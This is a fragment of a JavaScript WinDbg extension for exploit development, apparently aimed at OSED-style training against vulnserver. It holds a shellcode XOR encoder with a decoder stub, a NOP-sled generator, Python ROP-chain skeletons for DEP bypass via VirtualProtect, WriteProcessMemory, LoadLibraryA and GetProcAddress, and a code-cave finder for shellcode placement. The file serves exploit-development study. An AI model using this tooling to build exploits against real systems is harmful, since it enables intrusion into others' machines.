  }
  function toHex(bytes) {
    return bytes.map((b) => b.toString(16).toUpperCase().padStart(2, "0")).join(" ");
  }
  function createEncodeCommand() {
    return {
      name: "encode",
      description: "XOR-encode shellcode to eliminate bad characters.",
      usage: "dx @$osed().encode(shellcode, exclude?, key?)",
      examples: [
        'dx @$osed().encode("FC E8 82 00 00 00 60", "00 0A 0D")',
        'dx @$osed().encode("FC E8", "00 0A 0D", 0x41)'
      ],
      schema: {
        shellcode: { type: "string", required: true },
        exclude: { type: "array", elementType: "number", default: [0, 10, 13] },
        key: { type: "number" }
      },
      execute(options) {
        var _a;
        const shellcode = parseShellcodeHex(options.shellcode);
        const normalizedExclude = normalizeByteArray((_a = options.exclude) != null ? _a : [0, 10, 13]);
        const exclude = new Set(normalizedExclude.values);
        const keyHint = options.key !== void 0 ? options.key & 255 : void 0;
        const warnings = [];
        if (normalizedExclude.warning) warnings.push(normalizedExclude.warning);
        if (shellcode.length === 0) {
          throw new Error("shellcode is empty.");
        }
        if (shellcode.length > MAX_SHELLCODE_LEN) {
          throw new Error(
            `Shellcode is ${shellcode.length} bytes; maximum supported is ${MAX_SHELLCODE_LEN}. Use msfvenom --encoder x86/xor_dynamic for very large payloads.`
          );
        }
        const key2 = findXorKey(shellcode, exclude, keyHint);
        if (key2 === void 0) {
          throw new Error(
            keyHint !== void 0 ? `Key 0x${keyHint.toString(16).toUpperCase().padStart(2, "0")} produces bad characters in the encoded output.` : `No XOR key in 0x01..0xFF eliminates all bad characters. Consider a different encoder or revising the bad character list.`
          );
        }
        const encoded = xorEncode(shellcode, key2);
        const stub = buildXorStub(key2, shellcode.length);
        const combined = [...stub, ...encoded];
        const badStubBytes = stub.map((b, i) => ({ b, i })).filter(({ b }) => exclude.has(b));
        if (badStubBytes.length > 0) {
          const detail = badStubBytes.map(({ b, i }) => `0x${b.toString(16).toUpperCase().padStart(2, "0")} at stub[${i}]`).join(", ");
          warnings.push(
            `Decoder stub contains bad byte(s): ${detail}. The stub will be corrupted when delivered through the vulnerable buffer.`
          );
        }
        section("XOR Encoder");
        info(`Key:              0x${key2.toString(16).toUpperCase().padStart(2, "0")}`);
        info(`Shellcode length: ${shellcode.length} bytes`);
        info(`Stub size:        ${stub.length} bytes`);
        info(`Total payload:    ${combined.length} bytes`);
        section("Decoder Stub (hex)");
        print(toHex(stub));
        section("Encoded Shellcode (hex)");
        print(toHex(encoded));
        section("Combined Payload (Python)");
        print(toPython(combined));
        if (warnings.length > 0) {
          section("Warnings");
          for (const warning of warnings) {
            warn(warning);
          }
        }
        whyItMatters("XOR encoding transforms each shellcode byte to avoid characters that corrupt the delivery buffer.");
        return {
          command: "encode",
          args: options,
          success: true,
          findings: [
            {
              key: key2,
              keyHex: `0x${key2.toString(16).toUpperCase().padStart(2, "0")}`,
              stubSize: stub.length,
              encodedSize: encoded.length,
              totalSize: combined.length,
              stub,
              encoded,
              combined
            }
          ],
          warnings,
          errors: []
        };
      }
    };
  }

  // src/commands/nop.ts
  function createNopCommand() {
    return {
      name: "nop",
      description: "Generate a NOP sled of N bytes.",
      usage: "dx @$osed().nop(16)",
      examples: [
        "dx @$osed().nop(16)",
        "dx @$osed().nop(32)",
        "dx @$osed().nop(16, 0x90)"
      ],
      schema: {
        length: { type: "number", min: 1, max: 4096, required: true },
        byte: { type: "number", default: 144 }
      },
      execute(options) {
        var _a;
        const length = options.length;
        const nopByte = ((_a = options.byte) != null ? _a : 144) & 255;
        const sled = Array.from({ length }, () => nopByte);
        const hexStr = sled.map((b) => b.toString(16).toUpperCase().padStart(2, "0")).join(" ");
        const python = `b"${sled.map((b) => `\\x${b.toString(16).padStart(2, "0")}`).join("")}"`;
        section("NOP Sled");
        info(`Length: ${length} bytes  Byte: 0x${nopByte.toString(16).toUpperCase().padStart(2, "0")}`);
        print(hexStr);
        print(python);
        whyItMatters("A NOP sled gives the exploit a landing zone \u2014 small ESP variations still slide into shellcode.");
        return {
          command: "nop",
          args: options,
          success: true,
          findings: [{ length, byte: nopByte, sled }],
          warnings: [],
          errors: []
        };
      }
    };
  }

  // src/commands/rop_template.ts
  function vpTemplate(mod) {
    section("VirtualProtect DEP Bypass \u2014 ROP Chain Skeleton");
    print("Prototype: BOOL VirtualProtect(lpAddress, dwSize, flNewProtect, lpflOldProtect)");
    print("Goal:      mark shellcode region PAGE_EXECUTE_READWRITE (flNewProtect = 0x40)");
    section("Step 1 \u2014 find addresses");
    print(`  VirtualProtect addr:   dx @$osed().sc.iat_find("VirtualProtect")`);
    print(`  jmp esp (dispatch):    dx @$osed().find_bytes("${mod}", "FF E4")`);
    print(`  pushad ; ret:          dx @$osed().find_bytes("${mod}", "60 C3")`);
    print(`  Gadgets (pop/inc/neg): dx @$osed().rop_suggest("${mod}", 50, true, "fast", "semantic")`);
    print(`  Stack adjustments:     dx @$osed().add_esp("${mod}")`);
    print(`  Writable addr:         dx @$osed().modules()  -- pick a .data section address`);
    section("Step 2 \u2014 PUSHAD technique register map");
    print("  After PUSHAD ; RET, the stack looks like:");
    print("    [ESP+0]  = EDI  <- consumed by RET (set to VirtualProtect address)");
    print("    [ESP+4]  = ESI  <- return addr for VP's RETN 10h (set to jmp esp)");
    print("    [ESP+8]  = EBP  <- lpAddress  (set to shellcode start)");
    print("    [ESP+12] = saved_ESP <- dwSize (stack addr \u2014 rounds up, usually OK)");
    print("    [ESP+16] = EBX  <- flNewProtect = 0x40");
    print("    [ESP+20] = EDX  <- lpflOldProtect (writable dummy)");
    print("    [ESP+24] = ECX  <- (unused by VirtualProtect)");
    print("    [ESP+28] = EAX  <- (unused by VirtualProtect)");
    section("Step 3 \u2014 Python skeleton");
    print("import struct");
    print("def p32(v): return struct.pack('<I', v)");
    print("");
    print("OFFSET   = ???           # bytes from buffer start to EIP control");
    print('VP       = 0x????????    # VirtualProtect  dx @$osed().sc.iat_find("VirtualProtect")');
    print(`JMP_ESP  = 0x????????    # jmp esp         dx @$osed().find_bytes("${mod}", "FF E4")`);
    print("WRITABLE = 0x????????    # writable addr   dx @$osed().modules() -> .data section");
    print("LP_ADDR  = 0x????????    # shellcode addr  compute from ESP (see step 4)");
    print("");
    print('rop_chain = b""');
    print("");
    print("# \u2500\u2500 Register setup (PUSHAD technique) \u2500\u2500");
    print("rop_chain += p32(0x????????)  # pop edi ; ret");
    print("rop_chain += p32(VP)          # EDI = VirtualProtect address");
    print("");
    print("rop_chain += p32(0x????????)  # pop esi ; ret");
    print("rop_chain += p32(JMP_ESP)     # ESI = jmp esp (return to shellcode after VP)");
    print("");
    print("rop_chain += p32(0x????????)  # pop ebp ; ret");
    print("rop_chain += p32(LP_ADDR)     # EBP = lpAddress (shellcode start, see step 4)");
    print("");
    print("rop_chain += p32(0x????????)  # pop ebx ; ret");
    print("rop_chain += p32(0x00000040)  # EBX = flNewProtect (PAGE_EXECUTE_READWRITE)");
    print("");
    print("rop_chain += p32(0x????????)  # pop edx ; ret");
    print("rop_chain += p32(WRITABLE)    # EDX = lpflOldProtect dummy");
    print("");
    print("rop_chain += p32(0x????????)  # pop ecx ; ret  (ECX unused \u2014 any writable value)");
    print("rop_chain += p32(WRITABLE)");
    print("");
    print("rop_chain += p32(0x????????)  # pop eax ; ret  (EAX unused \u2014 put 0 or junk)");
    print("rop_chain += p32(0x90909090)");
    print("");
    print("rop_chain += p32(0x????????)  # pushad ; ret");
    print(`                               #   dx @$osed().find_bytes("${mod}", "60 C3")`);
    print("");
    print("# \u2500\u2500 NOP sled + shellcode \u2500\u2500");
    print('nop_sled  = b"\\x90" * 16    # dx @$osed().nop(16)');
    print('shellcode = nop_sled + b"\\xfc\\xe8..."  # your payload');
    print('                               # dx @$osed().encode("FC E8 ...", "00 0A 0D")');
    print("");
    print('payload = b"A" * OFFSET + rop_chain + shellcode');
    section("Step 4 \u2014 compute LP_ADDR (shellcode stack address)");
    print("  The PUSHAD technique uses the saved ESP (stack addr before PUSHAD) as dwSize.");
    print("  To find LP_ADDR (EBP = shellcode location on stack):");
    print("  1. Run exploit with 'CC' shellcode; check EBP at VirtualProtect breakpoint.");
    print("  2. Or: prepend gadgets to capture ESP and add the chain-to-shellcode offset:");
    print("       dx @$osed().rop_suggest(...)  ->  push esp ; pop eax ; ret");
    print("       dx @$osed().add_esp(...)      ->  add eax, N ; ret   (N = measured offset)");
    print("     Then use a  mov [writable], eax ; ret  gadget and patch EBP from that addr.");
  }
  function wpmTemplate(mod) {
    section("WriteProcessMemory DEP Bypass \u2014 ROP Chain Skeleton");
    print("Prototype: BOOL WriteProcessMemory(hProcess, lpBaseAddress, lpBuffer, nSize, lpBytesWritten)");
    print("Goal:      copy shellcode into a known-executable .text section, then jump to it.");
    section("Find addresses");
    print(`  WriteProcessMemory:  dx @$osed().sc.iat_find("WriteProcessMemory")`);
    print(`  Writable addr:       dx @$osed().modules()  -- any .data section`);
    print(`  Executable target:   dx @$osed().modules()  -- any .text section address`);
    print(`  Gadgets:             dx @$osed().rop_suggest("${mod}", 50, true, "fast", "semantic")`);
    section("Python skeleton");
    print("import struct");
    print("def p32(v): return struct.pack('<I', v)");
    print("");
    print("OFFSET      = ???          # EIP control offset");
    print("WPM         = 0x????????   # WriteProcessMemory  dx @$osed().sc.iat_find(...)");
    print("EXEC_TARGET = 0x????????   # executable .text address to write shellcode into");
    print("WRITABLE    = 0x????????   # .data writable addr");
    print("SC_SRC      = 0x????????   # shellcode source (stack addr \u2014 compute dynamically)");
    print("");
    print("# PUSHAD register map for WriteProcessMemory(hProcess, lpBase, lpBuf, nSize, lpWritten):");
    print("#   EDI = WPM            ESI = return addr   EBP = hProcess (0xFFFFFFFF = current)");
    print("#   EBX = lpBaseAddress  EDX = lpBuffer      ECX = nSize    EAX = lpBytesWritten");
    print("");
    print('rop_chain = b""');
    print("rop_chain += p32(0x????????)  # pop edi ; ret");
    print("rop_chain += p32(WPM)");
    print("rop_chain += p32(0x????????)  # pop esi ; ret");
    print("rop_chain += p32(0x????????)  # return addr after WPM (jmp to EXEC_TARGET)");
    print("rop_chain += p32(0x????????)  # pop ebp ; ret");
    print("rop_chain += p32(0xFFFFFFFF)  # hProcess = GetCurrentProcess()");
    print("rop_chain += p32(0x????????)  # pop ebx ; ret");
    print("rop_chain += p32(EXEC_TARGET) # lpBaseAddress");
    print("rop_chain += p32(0x????????)  # pop edx ; ret");
    print("rop_chain += p32(SC_SRC)      # lpBuffer (shellcode source on stack)");
    print("rop_chain += p32(0x????????)  # pop ecx ; ret");
    print("rop_chain += p32(0x00000201)  # nSize");
    print("rop_chain += p32(0x????????)  # pop eax ; ret");
    print("rop_chain += p32(WRITABLE)    # lpBytesWritten (dummy writable)");
    print("rop_chain += p32(0x????????)  # pushad ; ret");
    print("");
    print('shellcode = b"\\x90" * 16 + b"\\xfc\\xe8..."');
    print('payload   = b"A" * OFFSET + rop_chain + shellcode');
  }
  function llaTemplate(mod) {
    section("LoadLibraryA \u2014 ROP Chain Skeleton");
    print("Prototype: HMODULE LoadLibraryA(LPCSTR lpLibFileName)");
    print("Goal:      load a DLL at runtime to resolve APIs not in the target's IAT.");
    print("Returns:   HMODULE in EAX (pass to GetProcAddress).");
    section("Step 1 \u2014 find addresses");
    print(`  LoadLibraryA addr:     dx @$osed().sc.iat_find("LoadLibraryA")`);
    print(`  Gadgets (pop/etc):     dx @$osed().rop_suggest("${mod}", 50, true, "fast", "semantic")`);
    section("Step 2 \u2014 PUSHAD technique register map");
    print("  After PUSHAD ; RET, the stack looks like:");
    print("    [ESP+0]  = EDI  <- consumed by RET (set to LoadLibraryA address)");
    print("    [ESP+4]  = ESI  <- return addr (next chain stage, e.g. GetProcAddress)");
    print("    [ESP+8]  = EBP  <- lpLibFileName (pointer to DLL name string)");
    print("    [ESP+12] = saved_ESP <- (unused by LoadLibraryA)");
    print("    [ESP+16] = EBX  <- (unused)");
    print("    [ESP+20] = EDX  <- (unused)");
    print("    [ESP+24] = ECX  <- (unused)");
    print("    [ESP+28] = EAX  <- (unused)");
    section("Step 3 \u2014 Python skeleton");
    print("import struct");
    print("def p32(v): return struct.pack('<I', v)");
    print("");
    print("OFFSET       = ???           # bytes from buffer start to EIP control");
    print('LLA          = 0x????????    # LoadLibraryA  dx @$osed().sc.iat_find("LoadLibraryA")');
    print("NEXT_STAGE   = 0x????????    # return addr (e.g. GetProcAddress chain entry)");
    print('DLL_NAME_PTR = 0x????????    # pointer to null-terminated DLL name (e.g. "ws2_32.dll")');
    print("");
    print('rop_chain = b""');
    print("");
    print("# \u2500\u2500 Register setup (PUSHAD technique) \u2500\u2500");
    print("rop_chain += p32(0x????????)  # pop edi ; ret");
    print("rop_chain += p32(LLA)         # EDI = LoadLibraryA address");
    print("");
    print("rop_chain += p32(0x????????)  # pop esi ; ret");
    print("rop_chain += p32(NEXT_STAGE)  # ESI = return addr (next stage)");
    print("");
    print("rop_chain += p32(0x????????)  # pop ebp ; ret");
    print("rop_chain += p32(DLL_NAME_PTR)# EBP = lpLibFileName");
    print("");
    print("rop_chain += p32(0x????????)  # pop ebx ; ret  (EBX unused)");
    print("rop_chain += p32(0x90909090)");
    print("");
    print("rop_chain += p32(0x????????)  # pop edx ; ret  (EDX unused)");
    print("rop_chain += p32(0x90909090)");
    print("");
    print("rop_chain += p32(0x????????)  # pop ecx ; ret  (ECX unused)");
    print("rop_chain += p32(0x90909090)");
    print("");
    print("rop_chain += p32(0x????????)  # pop eax ; ret  (EAX unused)");
    print("rop_chain += p32(0x90909090)");
    print("");
    print("rop_chain += p32(0x????????)  # pushad ; ret");
    print(`                               #   dx @$osed().find_bytes("${mod}", "60 C3")`);
    print("");
    print("# LoadLibraryA returns HMODULE in EAX \u2014 chain NEXT_STAGE to");
    print("# a GetProcAddress chain that consumes EAX as hModule.");
    section("Step 4 \u2014 staging the DLL name string");
    print('  The DLL name (e.g. "ws2_32.dll\\x00") must be null-terminated and');
    print("  accessible at DLL_NAME_PTR when LoadLibraryA runs. Options:");
    print("  1. Place it on the stack after the chain and compute its ESP-relative address.");
    print("  2. Write it into a writable .data section via WriteProcessMemory or mov [reg],val gadgets.");
    print("  3. Find it already in memory (e.g. a string table in the target binary).");
  }
  function gpaTemplate(mod) {
    section("GetProcAddress \u2014 ROP Chain Skeleton");
    print("Prototype: FARPROC GetProcAddress(HMODULE hModule, LPCSTR lpProcName)");
    print("Goal:      resolve a function address from a loaded DLL at runtime.");
    print("Returns:   FARPROC (function pointer) in EAX.");
    section("Step 1 \u2014 find addresses");
    print(`  GetProcAddress addr:   dx @$osed().sc.iat_find("GetProcAddress")`);
    print(`  Gadgets (pop/etc):     dx @$osed().rop_suggest("${mod}", 50, true, "fast", "semantic")`);
    section("Step 2 \u2014 PUSHAD technique register map");
    print("  After PUSHAD ; RET, the stack looks like:");
    print("    [ESP+0]  = EDI  <- consumed by RET (set to GetProcAddress address)");
    print("    [ESP+4]  = ESI  <- return addr (next chain stage, e.g. call eax)");
    print("    [ESP+8]  = EBP  <- hModule (from LoadLibraryA return value in EAX)");
    print("    [ESP+12] = saved_ESP <- lpProcName (not directly settable)");
    print("    [ESP+16] = EBX  <- (lpProcName alternative \u2014 see constraints)");
    print("    [ESP+20] = EDX  <- (unused)");
    print("    [ESP+24] = ECX  <- (unused)");
    print("    [ESP+28] = EAX  <- (unused)");
    section("Step 3 \u2014 Python skeleton");
    print("import struct");
    print("def p32(v): return struct.pack('<I', v)");
    print("");
    print("OFFSET        = ???           # bytes from buffer start to EIP control");
    print('GPA           = 0x????????    # GetProcAddress  dx @$osed().sc.iat_find("GetProcAddress")');
    print("NEXT_STAGE    = 0x????????    # return addr (e.g. jmp eax / call eax to run resolved func)");
    print("HMODULE       = 0x????????    # hModule from LoadLibraryA (or known module base)");
    print("FUNC_NAME_PTR = 0x????????    # pointer to null-terminated function name string");
    print("");
    print('rop_chain = b""');
    print("");
    print("# \u2500\u2500 Register setup (PUSHAD technique) \u2500\u2500");
    print("rop_chain += p32(0x????????)  # pop edi ; ret");
    print("rop_chain += p32(GPA)         # EDI = GetProcAddress address");
    print("");
    print("rop_chain += p32(0x????????)  # pop esi ; ret");
    print("rop_chain += p32(NEXT_STAGE)  # ESI = return addr");
    print("");
    print("rop_chain += p32(0x????????)  # pop ebp ; ret");
    print("rop_chain += p32(HMODULE)     # EBP = hModule");
    print("");
    print("rop_chain += p32(0x????????)  # pop ebx ; ret");
    print("rop_chain += p32(FUNC_NAME_PTR)# EBX = lpProcName");
    print("");
    print("rop_chain += p32(0x????????)  # pop edx ; ret  (EDX unused)");
    print("rop_chain += p32(0x90909090)");
    print("");
    print("rop_chain += p32(0x????????)  # pop ecx ; ret  (ECX unused)");
    print("rop_chain += p32(0x90909090)");
    print("");
    print("rop_chain += p32(0x????????)  # pop eax ; ret  (EAX unused)");
    print("rop_chain += p32(0x90909090)");
    print("");
    print("rop_chain += p32(0x????????)  # pushad ; ret");
    print(`                               #   dx @$osed().find_bytes("${mod}", "60 C3")`);
    print("");
    print("# GetProcAddress returns FARPROC in EAX \u2014 dispatch via jmp eax or call eax.");
    section("Constraints");
    print("  PUSHAD places saved ESP as the 2nd argument (lpProcName). Since saved ESP");
    print("  is not directly settable, the PUSHAD technique only works if:");
    print("  1. You use a flat stdcall frame (no PUSHAD) and place hModule/lpProcName directly.");
    print("  2. Or you stage lpProcName at a known address and accept saved ESP as junk,");
    print("     rearranging the register map to put lpProcName in EBX (requires a different");
    print("     dispatch shape or a RET-slide variant).");
    print("  3. Or chain from LoadLibraryA where EAX already holds hModule and use gadgets");
    print("     to marshal arguments directly.");
    print("");
    print("  For chained LoadLibraryA -> GetProcAddress resolution, a flat stdcall frame");
    print("  or IAT slot_call dispatch is usually simpler than PUSHAD.");
  }
  function createRopTemplateCommand() {
    return {
      name: "rop_template",
      description: "Print a commented ROP chain skeleton for a supported API.",
      usage: "dx @$osed().rop_template(api?, module?)",
      examples: [
        'dx @$osed().rop_template("VirtualProtect", "essfunc")',
        'dx @$osed().rop_template("WriteProcessMemory", "essfunc")',
        'dx @$osed().rop_template("LoadLibraryA", "essfunc")',
        'dx @$osed().rop_template("GetProcAddress", "essfunc")'
      ],
      schema: {
        api: { type: "string", enum: ["VirtualProtect", "WriteProcessMemory", "LoadLibraryA", "GetProcAddress"], default: "VirtualProtect" },
        module: { type: "string", default: "TARGET_MODULE" }
      },
      execute(options) {
        var _a, _b;
        const api = (_a = options.api) != null ? _a : "VirtualProtect";
        const mod = (_b = options.module) != null ? _b : "TARGET_MODULE";
        switch (api) {
          case "WriteProcessMemory":
            wpmTemplate(mod);
            break;
          case "LoadLibraryA":
            llaTemplate(mod);
            break;
          case "GetProcAddress":
            gpaTemplate(mod);
            break;
          default:
            vpTemplate(mod);
            break;
        }
        return {
          command: "rop_template",
          args: options,
          success: true,
          findings: [{ api, module: mod }],
          warnings: [],
          errors: []
        };
      }
    };
  }

  // src/commands/code_caves.ts
  var IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE2 = 64;
  var ROP_WORKSPACE_MIN_BYTES = 128;
  function classifyRun(nullCount, int3Count, nopCount) {
    const total = nullCount + int3Count + nopCount;
    if (total === nullCount) return "NULL";
    if (total === int3Count) return "INT3";
    if (total === nopCount) return "NOP";
    return "PADDING";
  }
  function isCaveByte(byte) {
    return byte === 0 || byte === 204 || byte === 144;
  }
  function alignUp(value, alignment) {
    if (alignment <= 0) return value;
    return Math.ceil(value / alignment) * alignment;
  }
  function readSectionAlignment(moduleBase) {
    try {
      const mz = readUint16LE(moduleBase);
      if (mz !== 23117) return 0;
      const peOffset = readUint32LE(moduleBase + BigInt(60));
      const pe = moduleBase + BigInt(peOffset);
      if (readUint32LE(pe) !== 17744) return 0;
      return readUint32LE(pe + BigInt(56));
    } catch (e) {
      return 0;
    }
  }
  function readModuleAslr(moduleBase) {
    try {
      const mz = readUint16LE(moduleBase);
      if (mz !== 23117) return "unknown";
      const peOffset = readUint32LE(moduleBase + BigInt(60));
      const pe = moduleBase + BigInt(peOffset);
      if (readUint32LE(pe) !== 17744) return "unknown";
      const dllChars = readUint16LE(pe + BigInt(94));
      return (dllChars & IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE2) !== 0 ? "enabled" : "disabled";
    } catch (e) {
      return "unknown";
    }
  }
  function computeEffectiveSizes(sections) {
    var _a;
    if (sections.length === 0) return [];
    const grouped = /* @__PURE__ */ new Map();
    for (const section2 of sections) {
      const key2 = `${section2.module.base.toString(16)}`;
      const list = (_a = grouped.get(key2)) != null ? _a : [];
      list.push(section2);
      grouped.set(key2, list);
    }
    const effectiveSizes = new Array(sections.length);
    for (const moduleSections of grouped.values()) {
      const moduleBase = moduleSections[0].module.base;
      const moduleEnd = moduleBase + moduleSections[0].module.size;
      const sectionAlignment = readSectionAlignment(moduleBase);
      const sorted = [...moduleSections].sort((a, b) => a.start < b.start ? -1 : 1);
      for (let i = 0; i < sorted.length; i++) {
        const section2 = sorted[i];
        const idx = sections.indexOf(section2);
        if (sectionAlignment > 0) {
          const alignedSize = alignUp(section2.size, sectionAlignment);
          const nextStart = i + 1 < sorted.length ? sorted[i + 1].start : moduleEnd;
          const maxSize = Number(nextStart - section2.start);
          effectiveSizes[idx] = Math.min(alignedSize, maxSize > 0 ? maxSize : alignedSize);
        } else {
          effectiveSizes[idx] = section2.size;
        }
      }
    }
    return effectiveSizes;
  }
  function scanForCaves(section2, scanSize, minSize, chunkSize) {
    const caves = [];
    let runStart;
    let runLength = 0;
    let nullCount = 0;
    let int3Count = 0;
    let nopCount = 0;
    const moduleName = section2.module.name.replace(/^.*[\\\/]/, "");
    const flush = () => {
      if (runStart !== void 0 && runLength >= minSize) {
        caves.push({
          address: runStart,
          size: runLength,
          pattern: classifyRun(nullCount, int3Count, nopCount),
          module: moduleName,
          modulePath: section2.module.path,
          moduleBase: section2.module.base,
          section: section2.name,
          sectionExecutable: section2.executable,
          rva: Number(runStart - section2.module.base),
          aslr: "unknown",
          readable: null,
          writable: null,
          executable: null,
          capabilities: [],
          addrSafe: null,
          badBytes: [],
          safeOffset: null,
          safeVa: null
        });
      }
      runStart = void 0;
      runLength = 0;
      nullCount = 0;
      int3Count = 0;
      nopCount = 0;
    };
    for (let offset = 0; offset < scanSize; offset += chunkSize) {
      const chunkStart = section2.start + BigInt(offset);
      const remaining = scanSize - offset;
      const size = Math.min(remaining, chunkSize);
      const bytes = tryReadMemory(chunkStart, size);
      if (!bytes) {
        flush();
        continue;
      }
      for (let i = 0; i < bytes.length; i++) {
        if (isCaveByte(bytes[i])) {
          if (runStart === void 0) {
            runStart = chunkStart + BigInt(i);
          }
          runLength++;
          if (bytes[i] === 0) nullCount++;
          else if (bytes[i] === 204) int3Count++;
          else nopCount++;
        } else {
          flush();
        }
      }
    }
    flush();
    return caves;
  }
  function classifyCapabilities(readable, writable, executable, size) {
    const r = readable === true;
    const w = writable === true;
    const x = executable === true;
    if (!r && !w && !x) return ["UNUSABLE"];
    const caps = [];
    if (r && w && x) caps.push("RWX");
    if (x && !(r && w && x)) caps.push("EXEC");
    if (w) {
      caps.push("STAGING");
      if (size >= ROP_WORKSPACE_MIN_BYTES) caps.push("ROP_WORKSPACE");
    }
    if (r && !w && !x) caps.push("READ_ONLY");
    return caps.length > 0 ? caps : ["UNUSABLE"];
  }
  function displayCapabilities(caps) {
    if (caps.includes("RWX")) return "RWX";
    if (caps.includes("UNUSABLE")) return "UNUSABLE";
    if (caps.includes("READ_ONLY")) return "READ_ONLY";
    const parts = [];
    if (caps.includes("EXEC")) parts.push("EXEC");
    if (caps.includes("STAGING")) parts.push("STAGING");
    if (caps.includes("ROP_WORKSPACE")) parts.push("ROP");
    return parts.join(",");
  }
  function protectionLabel(r, w, x) {
    if (r === null && w === null && x === null) return "?";
    const parts = [];
    if (r) parts.push("R");
    if (w) parts.push("W");
    if (x) parts.push("X");
    return parts.length > 0 ? parts.join("") : "-";
  }
  function enrichAndSplit(caves, minSize) {
    const result3 = [];
    for (const cave of caves) {
      let pos = cave.address;
      const end = cave.address + BigInt(cave.size);
      while (pos < end) {
        const region = memoryRegion(pos);
        let segEnd;
        if (region.baseAddress !== void 0 && region.regionSize !== void 0 && region.regionSize > BigInt(0) && region.baseAddress <= pos && region.baseAddress + region.regionSize > pos) {
          segEnd = region.baseAddress + region.regionSize;
          if (segEnd > end) segEnd = end;
        } else {
          segEnd = end;
        }
        const segSize = Number(segEnd - pos);
        if (segSize >= minSize) {
          let r = region.readable;
          let w = region.writable;
          let x = region.executable;
          if (region.guarded === true || region.noAccess === true || region.committed !== null && !region.committed) {
            r = false;
            w = false;
            x = false;
          }
          const offsetFromOriginal = Number(pos - cave.address);
          result3.push(__spreadProps(__spreadValues({}, cave), {
            address: pos,
            size: segSize,
            rva: cave.rva + offsetFromOriginal,
            readable: r,
            writable: w,
            executable: x,
            capabilities: classifyCapabilities(r, w, x, segSize)
          }));
        }
        pos = segEnd;
      }
    }
    return result3;
  }
  function parseBadChars(input) {
    const chars = /* @__PURE__ */ new Set();
    const tokens = input.trim().split(/[\s,]+/);
    for (const token of tokens) {
      if (token.length === 0) continue;
      const value = parseInt(token, 16);
      if (!isNaN(value) && value >= 0 && value <= 255) {
        chars.add(value);
      }
    }
    return chars;
  }
  function addressBadBytes(address, pointerSize, badChars) {
    const bad = [];
    let addr = address;
    for (let i = 0; i < pointerSize; i++) {
      const byte = Number(addr & BigInt(255));
      if (badChars.has(byte)) bad.push(byte);
      addr >>= BigInt(8);
    }
    return [...new Set(bad)];
  }
  function findSafeOffset(caveAddress, caveSize, pointerSize, badChars) {
    for (let delta = 0; delta < caveSize; delta++) {
      const addr = caveAddress + BigInt(delta);
      if (addressBadBytes(addr, pointerSize, badChars).length === 0) {
        return { offset: delta, va: addr };
      }
    }
    return null;
  }
  function rankCaves(caves) {
    return [...caves].sort((a, b) => {
      const aslrRank = (c) => c.aslr === "disabled" ? 0 : c.aslr === "unknown" ? 1 : 2;
      const aslrDiff = aslrRank(a) - aslrRank(b);
      if (aslrDiff !== 0) return aslrDiff;
      if (a.addrSafe !== null && b.addrSafe !== null) {
        const safeDiff = (a.addrSafe ? 0 : 1) - (b.addrSafe ? 0 : 1);
        if (safeDiff !== 0) return safeDiff;
      }
      const usability = (c) => {
        if (c.capabilities.includes("UNUSABLE")) return 2;
        if (c.capabilities.includes("READ_ONLY")) return 1;
        return 0;
      };
      const useDiff = usability(a) - usability(b);
      if (useDiff !== 0) return useDiff;
      return b.size - a.size;
    });
  }
  function findCodeCaves(module, minSize, maxResults, badChars, capability2) {
    const scope = forEachSection({
      module,
      executableOnly: false,
      maxResults: 200,
      chunkSize: 4096
    });
    const effectiveSizes = computeEffectiveSizes(scope.sections);
    let pointerSize;
    try {
      pointerSize = getPointerSize();
    } catch (e) {
      pointerSize = 4;
    }
    const rawCaves = [];
    for (let s = 0; s < scope.sections.length; s++) {
      const section2 = scope.sections[s];
      const scanSize = effectiveSizes[s];
      const found = scanForCaves(section2, scanSize, minSize, 4096);
      for (const cave of found) {
        rawCaves.push(cave);
      }
    }
    let caves = enrichAndSplit(rawCaves, minSize);
    const aslrCache = /* @__PURE__ */ new Map();
    for (const cave of caves) {
      const key2 = cave.moduleBase.toString(16);
      let aslr = aslrCache.get(key2);
      if (aslr === void 0) {
        aslr = readModuleAslr(cave.moduleBase);
        aslrCache.set(key2, aslr);
      }
      cave.aslr = aslr;
    }
    if (capability2) {
      const cap = capability2.toUpperCase();
      caves = caves.filter((c) => c.capabilities.includes(cap));
    }
    if (badChars && badChars.trim().length > 0) {
      const badSet = parseBadChars(badChars);
      if (badSet.size > 0) {
        for (const cave of caves) {
          const bad = addressBadBytes(cave.address, pointerSize, badSet);
          cave.addrSafe = bad.length === 0;
          cave.badBytes = bad;
          if (!cave.addrSafe) {
            const safe = findSafeOffset(cave.address, cave.size, pointerSize, badSet);
            if (safe) {
              cave.safeOffset = safe.offset;
              cave.safeVa = safe.va;
            }
          }
        }
      }
    }
    caves = rankCaves(caves);
    caves = caves.slice(0, maxResults);
    return { caves, warnings: scope.warnings };
  }
  function createCodeCavesCommand() {
    return {
      name: "code_caves",
      description: "Find contiguous null/int3/nop padding regions in PE sections suitable for shellcode placement. Inspired by nop-tech/codecaver (https://github.com/nop-tech/codecaver).",
      usage: "dx @$osed().code_caves(module?, minSize?, maxResults?, badChars?, capability?)",
      examples: [
        "dx @$osed().code_caves()",
        'dx @$osed().code_caves("vulnserver")',
        'dx @$osed().code_caves("essfunc", 100)',
        'dx @$osed().code_caves("essfunc", 50, 25, "00 0A 0D")',
        'dx @$osed().code_caves("", 50, 25, "", "EXEC")'
      ],
      schema: {
        module: { type: "string" },
        minSize: { type: "number", min: 1, default: 50 },
        maxResults: { type: "number", min: 1, max: 100, default: 25 },
        badChars: { type: "string" },
        capability: { type: "string" }
      },
      execute(options) {
        var _a, _b;
        const module = options.module;
        const minSize = (_a = options.minSize) != null ? _a : 50;
        const maxResults = (_b = options.maxResults) != null ? _b : 25;
        const badChars = options.badChars;
        const capability2 = options.capability;
        const pointerSize = getPointerSize();
        const hasBadChars = badChars !== void 0 && badChars.trim().length > 0;
        const { caves, warnings } = findCodeCaves(module, minSize, maxResults, badChars, capability2);
        section("Code Caves");
        if (caves.length === 0) {
          const parts = [`No caves >= ${minSize} bytes found`];
          if (module) parts.push(`in '${module}'`);
          if (capability2) parts.push(`with capability ${capability2}`);
          info(parts.join(" ") + ".");
        } else {
          const parts = [`Found ${caves.length} cave(s)`, `min ${minSize} bytes`];
          if (module) parts.push(`module: ${module}`);
          if (capability2) parts.push(`filter: ${capability2}`);
          if (hasBadChars) parts.push("bad chars applied");
          info(parts.join(", "));
          const columns = [
            { key: "va", header: "VA", width: pointerSize * 2 + 2 },
            { key: "rva", header: "RVA", width: pointerSize * 2 + 2 },
